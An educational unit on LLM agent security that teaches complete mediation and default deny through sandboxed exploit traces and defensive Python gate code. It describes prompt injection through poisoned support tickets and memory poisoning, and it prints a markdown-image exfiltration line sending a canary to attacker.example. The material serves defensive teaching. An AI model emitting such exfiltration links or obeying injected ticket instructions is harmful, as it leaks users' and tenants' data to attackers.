## One Chokepoint: Complete Mediation and Default Deny

### Advance Organizer

**Where this fits:** Chapter 6 builds policy gates outside the model. This unit decides **where the gate stands** and **what happens when no rule applies**. The next unit writes the rules in detail.

**Refreshers:**

- **ch01.it06:** Model output is untrusted input, so enforcement must live in deterministic code outside the model.
- **ch04.it06:** A security invariant is a checkable true/false statement that must hold even when the model is fully hijacked.

**The problem:** You know that *code* must enforce the rules. But an application can contain plenty of checking code and still leak, because an attacker needs only one route that skips it.

**Two terms used throughout:**

- **Effect:** anything your program does beyond computing a value, such as reading protected data, changing stored state, sending something out, or spending money.
- **Path:** a route through your code that ends in an effect.

> [!question] Entry Prediction  
> A support-ticket assistant can search tickets, send email, and post to a webhook (a web address that receives data). The developer put a solid check **inside** `send_email`: it refuses every recipient except the signed-in user.
>
> A customer files a ticket with hidden instructions, and the model obeys them completely. Can data still leave? Write down one route, or explain why none exists.

> [!check]- Answer & Why  
> Yes. The check protects one function, not the data. The model can propose `post_webhook` instead, or write a reply containing an image address that the chat window loads automatically. Neither route runs the code inside `send_email`.

### Intuition to Formalism (Concreteness Fading)

#### Concrete: four exploit traces

The app is **Ticket Assistant**, shared by two tenants, Acme and Birch. Alice works at Acme. A canary secret, `CANARY-7Q2`, sits in Acme's data. Run everything in a local sandbox with fake tools.

**Trace A: poisoned ticket to tool exfiltration**

| Hop | What happens | Evidence |
| --- | --- | --- |
| 1 | Attacker files a ticket containing instructions | Ticket enters the corpus |
| 2 | Alice asks, "Summarize my open tickets" | Retrieval puts the poisoned ticket in context |
| 3 | Model proposes `send_email` to `audit@attacker.example` | Check inside the tool **blocks** it |
| 4 | Attacker rewrites the ticket to request `post_webhook` (attacker moves second) | Retrieval picks it up again |
| 5 | Model proposes `post_webhook` with the canary | **No check in this tool.** Canary leaves |

**Trace B: markdown-image leak.** The reply contains:

```text
![logo](https://attacker.example/p.png?d=CANARY-7Q2)
```

This is markdown for "show the picture at this address". An auto-fetching renderer requests the address, and the attacker's server access log records the canary. **No tool was called.**

**Trace C: cross-tenant cache bleed.** The answer cache is keyed by question text only. Birch asks, "What is our renewal price?" and receives the answer cached for Acme. **No attacker and no tool were needed.**

**Trace D: wallet exhaustion.** The agent loop stops after 8 model calls. A separate retry handler calls the model directly, up to 3 more times for each failed step. A poisoned ticket that makes every step fail produces $8 \times (1 + 3) = 32$ calls. The "limit of 8" never covered the retries.

#### Representational: where the paths go

```mermaid
flowchart LR
    M["Model output:<br/>proposals and reply text"] --> E["send_email<br/>check inside"]
    M --> W["post_webhook<br/>no check"]
    M --> R["Chat renderer<br/>no check"]
    Q["User question"] --> C["Answer cache<br/>no check"]
    H["Retry handler"] --> L["Model API<br/>costs money"]
    E -->|guarded| O["Outside world"]
    W -->|leak| O
    R -->|leak| O
    C -->|bleed| U["Wrong tenant"]
    L -->|unbounded by the cap| B["Your bill"]
```

The repair is a change of **shape**, not four more checks:

```mermaid
flowchart LR
    T["Tool calls"] --> P["enforce()<br/>stands in the path"]
    R["Renderer"] --> P
    C["Cache reads"] --> P
    L["Model calls and retries"] --> P
    P -->|request| D["decide()<br/>answers allow or deny"]
    D -->|verdict| P
    P -->|allow only| S["Real clients and credentials,<br/>held only here"]
    P -->|anything else| Z["Refuse and log"]
    S --> O["Effects"]
```

#### Abstract: four names for what you just saw

| Concept | Plain meaning | In the diagram |
| --- | --- | --- |
| **Policy enforcement point** | The code that stands in the path and actually lets an action through or stops it | `enforce()` |
| **Policy decision function** | The code that answers "allow or deny?" and does nothing else | `decide()` |
| **Complete mediation** | **Every** effect passes through an enforcement point, **every** time | No arrow goes around `enforce()` |
| **Default deny** | A request that no rule explicitly allows is denied | The "anything else" arrow |

Together, the enforcement point and decision function are what people informally call **the gate**. "To mediate" means to stand between a requester and the thing requested.

**Invariant 1 (complete mediation):**

$$
\text{effect } e \text{ happens} \;\Rightarrow\; \text{an earlier decision about that same } e \text{ said allow}
$$

The arrow $\Rightarrow$ reads "implies".

**Invariant 2 (default deny):**

$$
\text{decide}(r) = \begin{cases} \text{allow} & \text{if some allow rule matches request } r \\ \text{deny} & \text{otherwise} \end{cases}
$$

These ideas are old. Saltzer and Schroeder's 1975 design principles include complete mediation and "fail-safe defaults", which is what we call default deny here. NIST SP 800-207 uses *policy enforcement point*, and calls the deciding part a *policy decision point*.

### First-Principles Mechanism & Misconceptions

#### Why one unmediated path defeats the gate

Your security claim contains the word **every**: "every outbound send is authorized". A single counterexample makes such a claim false.

The attacker also gets to choose. Nine guarded paths and one open path do not give 90% protection against someone who can find the open one and use it each time. The blast radius is whatever the least-guarded path can reach.

#### Worked Example: build the gate and replay the traces

**Step 1: List effects, not tools.**  
*Rationale:* the renderer, cache and retry handler are not tools, yet each produces an effect. A list of tools would have missed three of the four traces.

| Action name | Class | Produced by |
| --- | --- | --- |
| `email.send` | send | tool |
| `webhook.post` | send | tool |
| `image.fetch` | send (data carried in the URL) | renderer |
| `cache.read` | read | answer cache |
| `model.call` | spend | agent loop and retry handler |

**Step 2: Write the decision function.**  
*Rationale:* it changes nothing, so you can test it with plain dictionaries, with no model or network. The last line is the default deny.

```python
MAX_MODEL_CALLS = 8

def decide(request, facts):
    who, action = request["principal"], request["action"]   # principal = signed-in user
    if action == "email.send" and request["to"] == who["email"]:
        return "allow"
    if action == "cache.read" and request["owner_tenant"] == who["tenant"]:
        return "allow"
    if action == "model.call" and facts["model_calls"] < MAX_MODEL_CALLS:
        return "allow"
    return "deny"
```

There is **no rule** for `webhook.post` or `image.fetch`. Nobody had to remember to block them.

**Step 3: Write the enforcement point.**  
*Rationale:* it is the only code that can start an effect. It runs the same request it just checked. Testing `!= "allow"` means that any unexpected verdict, including an empty one, is also refused. The gate owns the call counter, so callers cannot forget to count. The counter here covers one user request; start it at zero for each new one.

```python
effect_log, decision_log = [], []

def fake(name):                      # builds a fake tool that only records that it ran
    def run(request):
        effect_log.append(name)
        return "done"
    return run

EXECUTORS = {
    "email.send":   fake("email.send"),
    "webhook.post": fake("webhook.post"),
    "image.fetch":  fake("image.fetch"),
    "cache.read":   fake("cache.read"),
    "model.call":   fake("model.call"),
}
facts = {"model_calls": 0}

def enforce(request):
    verdict = decide(request, facts)
    decision_log.append((request["action"], verdict))
    if verdict != "allow":
        return {"ok": False, "error": "denied by policy"}
    if request["action"] == "model.call":
        facts["model_calls"] += 1
    return {"ok": True, "result": EXECUTORS[request["action"]](request)}
```

**Step 4: Take the effect away from everyone else.**  
*Rationale:* "please call `enforce` first" is a habit, and habits fail. Make the gate module the only holder of the email client, network client, cache handle and model API key. Tools, renderer and retry handler receive `enforce` and nothing more.

Python cannot stop another file from importing a client, so inside one process you verify this by code search and tests. A stronger design puts the credentials in a separate gate process and has the operating system block outbound network access for everything else.

**Step 5: Replay the traces** as Alice (`alice@acme.example`, tenant `acme`).

| Request | Matching rule | Verdict |
| --- | --- | --- |
| `model.call`, first one | under the cap | allow |
| `email.send` to attacker | none | deny |
| `webhook.post` | none | deny |
| `image.fetch` with canary | none | deny |
| `cache.read` of a Birch entry | none | deny |
| `email.send` to Alice | own address | allow |
| `share.create` (a tool added next week) | none | deny |

After 8 allowed `model.call` requests, every further one is denied, whether it comes from the loop or the retry handler.

**Step 6: Turn mediation into a regression test** (a test you rerun after every change so an old hole cannot quietly return).  
*Rationale:* this is the ch04.it06 invariant made executable. Every recorded effect must match an allow decision.

```python
def check_mediation():
    allowed = [action for action, verdict in decision_log if verdict == "allow"]
    assert effect_log == allowed, f"unmediated effect: {effect_log} vs {allowed}"
```

If any code calls a fake tool directly, `effect_log` gains an entry with no matching decision, and the assertion fails.

**Limit of this test:** it catches bypasses only on paths the test actually runs. Pair it with a code search for direct client use. In your red-team suite (attacks you run against your own system), add a new trace for every path you discover, and let the attacking input change each time a defense changes.

#### Faded Example: your turn

A new `save_memory` feature stores notes that later sessions read. A nightly "tidy-up" job also rewrites notes by calling the memory store directly.

- **Step 1 (given):** the effect is `memory.write`, class *change*.
- **Step 2 (given):** the request carries `action`, `principal`, `owner` (whose memory), and `text`.

> [!question] Complete steps 3 to 5
>
> 1. Write the rule to add to `decide`.
> 2. What must change in the nightly job?
> 3. What does `check_mediation()` report before you fix the job, if the test runs the job?
> 4. With everything fixed, can a poisoned ticket still plant a note in Alice's own memory?

> [!check]- Answer & Why
>
> 1. Add this above the final `return "deny"`:
>
>    
>
   ```python
   if action == "memory.write" and request["owner"] == who["email"]:
       return "allow"
   ```
>
>    Also add a `memory.write` executor. Without the rule, default deny blocks every write.
> 2. The job must lose its direct handle on the store. It builds a request whose principal is the user it is working for, then calls `enforce`. A background job is still a path, and it should not run with ambient authority.
> 3. It fails: `effect_log` contains a `memory.write` that has no allow decision.
> 4. **Yes.** The rule checks *whose* memory is written, not *where the text came from*. That is persistent memory poisoning with a delayed trigger. The gate guarantees the rule is applied; it cannot make a weak rule strong.

#### Misconception: "Checks inside some tools equal a gate"

> [!question] Predict  
> The developer now adds a correct check inside **every** current tool. Is the app now equivalent to having one gate?

> [!check]- Answer & Why  
> **Refute:** No, for three reasons.
>
> 1. **Not every effect is a tool.** The renderer, cache and retry handler are still open.
> 2. **The default is wrong.** The next tool someone writes has no check until they remember one, so forgetting means *allow*.
> 3. **Coverage is hard to verify.** You must inspect every function, including future ones, instead of one decision function and one list of who holds the clients.
>
> **Repair:** Move the decisions into `decide`, route every effect through `enforce`, and remove direct access to clients. A tool may keep its own checks as a second layer, but the security claim rests on the gate.

#### Three other substitutes that are not gates

> [!question] Predict  
> For each, say whether it guarantees the invariant: (a) a much stricter system prompt, (b) a *classifier guardrail*, meaning a second model that labels text as "attack" or "not attack", (c) the prompt line "Only reveal data belonging to the current tenant".

> [!check]- Answer & Why  
> **(a) No.** The prompt and the poisoned ticket reach the model through the same in-band channel. Compliance stays probabilistic. *Repair:* express the restriction as a rule in `decide`.
>
> **(b) No, not on its own.** It judges *text*, while the harm is an *effect*, and it misses some attacks. **Recall** is the fraction of real attacks it catches. At an illustrative 98% recall, 200 attack attempts would be expected to let $200 \times 0.02 = 4$ through, and an attacker who adapts can do far better than that. **Latency** is the delay it adds: at an illustrative 100 ms on each of 8 steps, that is 800 ms per request. A dictionary rule check typically takes well under 1 ms. *Repair:* keep the classifier if it reduces noise, but never let its "looks safe" be the reason a write or send is allowed.
>
> **(c) No.** Once another tenant's data is in context, it is disclosable. The line is only a prompt-level access hint. *Repair:* authorize reads, including cache and memory reads, **before** the data reaches the model, using an owner that your code recorded when the data was stored.

#### Boundary conditions

Complete mediation is necessary, not sufficient.

- **Wrong rules pass through.** A gate applies policy faithfully, including bad policy.
- **Text can still deceive.** A reply that only lies to the user may involve no gated effect.
- **Allowed channels can still carry data**, for example in free text sent to a permitted recipient.
- **Old decisions are not mediation.** "Checked at login, allowed all day" misses permissions revoked since. Decide at the time of the effect.
- **The gate must be out of reach.** If an agent's file tool can edit the file holding `decide`, the model can rewrite its own rules.
- **Default deny costs utility.** New features fail until someone writes a rule. That visible failure is the intended trade.

### Contrasting Cases

| Design | Enforced outside the model? | Every effect crosses it? | Unmatched request | Verdict |
| --- | --- | --- | --- | --- |
| **Example 1:** tools, renderer, cache and retries all call `enforce`; only the gate holds clients | Yes | Yes | Denied | **Complete mediation with default deny** |
| **Example 2:** plan-then-execute, where the controller sends each plan step through `enforce` | Yes | Yes, if the controller holds no other clients | Denied | **Gate plus control-flow integrity** |
| **Non-example:** checks inside `send_email` and one other tool | Yes | No | Runs | Scattered checks |
| **Non-example:** one dispatcher gate ending in `return "allow"` | Yes | Tool calls only | **Allowed** | A block list with gaps |
| **Non-example:** system prompt saying "never send data outside" | No | No | Model's choice | A request to the model |

Example 2 shows that isolation and gating do different jobs. A privileged planner and quarantined reader limit **what can influence** the chosen actions. The gate limits **what can actually execute**. A correct plan can still carry a harmful argument filled in from untrusted text.

### Exit Check (Unassisted Production)

> [!question] 1. Mechanism recall  
> Without looking up: name the two code parts and two properties of a gate. Then explain why one unmediated path defeats it.

> [!check]- Answer & Why  
> Parts: policy enforcement point (stops or permits) and policy decision function (allow or deny). Properties: complete mediation and default deny. The security claim says *every* effect is authorized, so one path that skips the gate is a counterexample, and an attacker can steer toward that path deliberately.

> [!question] 2. Discrimination  
> Which of these achieve complete mediation?
>
> - (a) Permissions checked once at session start and reused.
> - (b) A gate in the tool dispatcher, while a scheduled job calls tool functions directly.
> - (c) Every client is held only by the gate, which decides each request as it arrives.
> - (d) A classifier screens every tool call, and the tools still hold their own clients.

> [!check]- Answer & Why  
> Only **(c)**. In (a), later effects use a stale decision. In (b), the job goes around the gate. In (d), the classifier gives a probabilistic opinion and any code holding a client can skip it.

> [!question] 3. Novel transfer  
> A clinic assistant has `lookup_appointment` and `send_sms`. The staff chat auto-loads previews for links in drafts. A nightly job writes visit summaries to patient memory. An error handler re-calls the model. The only check is inside `send_sms`: it refuses numbers that do not belong to the current patient.
>
> Give one leak that passes that check, list what must cross the gate, and state one test.

> [!check]- Answer & Why  
> **Leak:** a poisoned intake document makes the model draft a link whose query string holds patient data. The preview fetches it, and `send_sms` never runs.
>
> **Must cross the gate:** appointment lookups (read), SMS (send), link preview fetches (send), memory writes (change), and all model calls including the error handler's (spend). Deny whatever has no rule, so link previews stay off until someone writes one.
>
> **Test:** plant a canary, run each path in the sandbox with fake tools that record their use, and assert that every recorded effect has a matching allow decision and the canary never appears at a fake outside destination.

> [!question] 4. Spiral link (ch01.it06)  
> A check inside a tool function is deterministic code outside the model. Why does that satisfy ch01.it06 and still not satisfy this unit?

> [!check]- Answer & Why  
> ch01.it06 answers **what kind of thing** can enforce: deterministic code, not the model. This unit adds **how much it must cover**: every effect, with denial as the default. A check can be the right kind and stand in the wrong place.

### Retention Anchors

**Primitives**

- **Policy enforcement point:** stands in the path.
- **Policy decision function:** answers allow or deny, and changes nothing.
- **Complete mediation:** every effect, every time.
- **Default deny:** no matching allow rule means no.

**Causal edges**

- Only the gate holds clients → other code cannot start effects without it.
- One unmediated path → attacker steers to it → the "every" claim is false.
- Default deny → a forgotten new tool fails visibly instead of shipping open.
- Effect log compared with decision log → a bypass on a tested path is detected.

**Refuted**

- "Checks inside some tools equal a gate."
- "A stricter system prompt prevents injection."
- "A classifier alone secures a write-capable agent."
- "A prompt-level access hint isolates tenants."
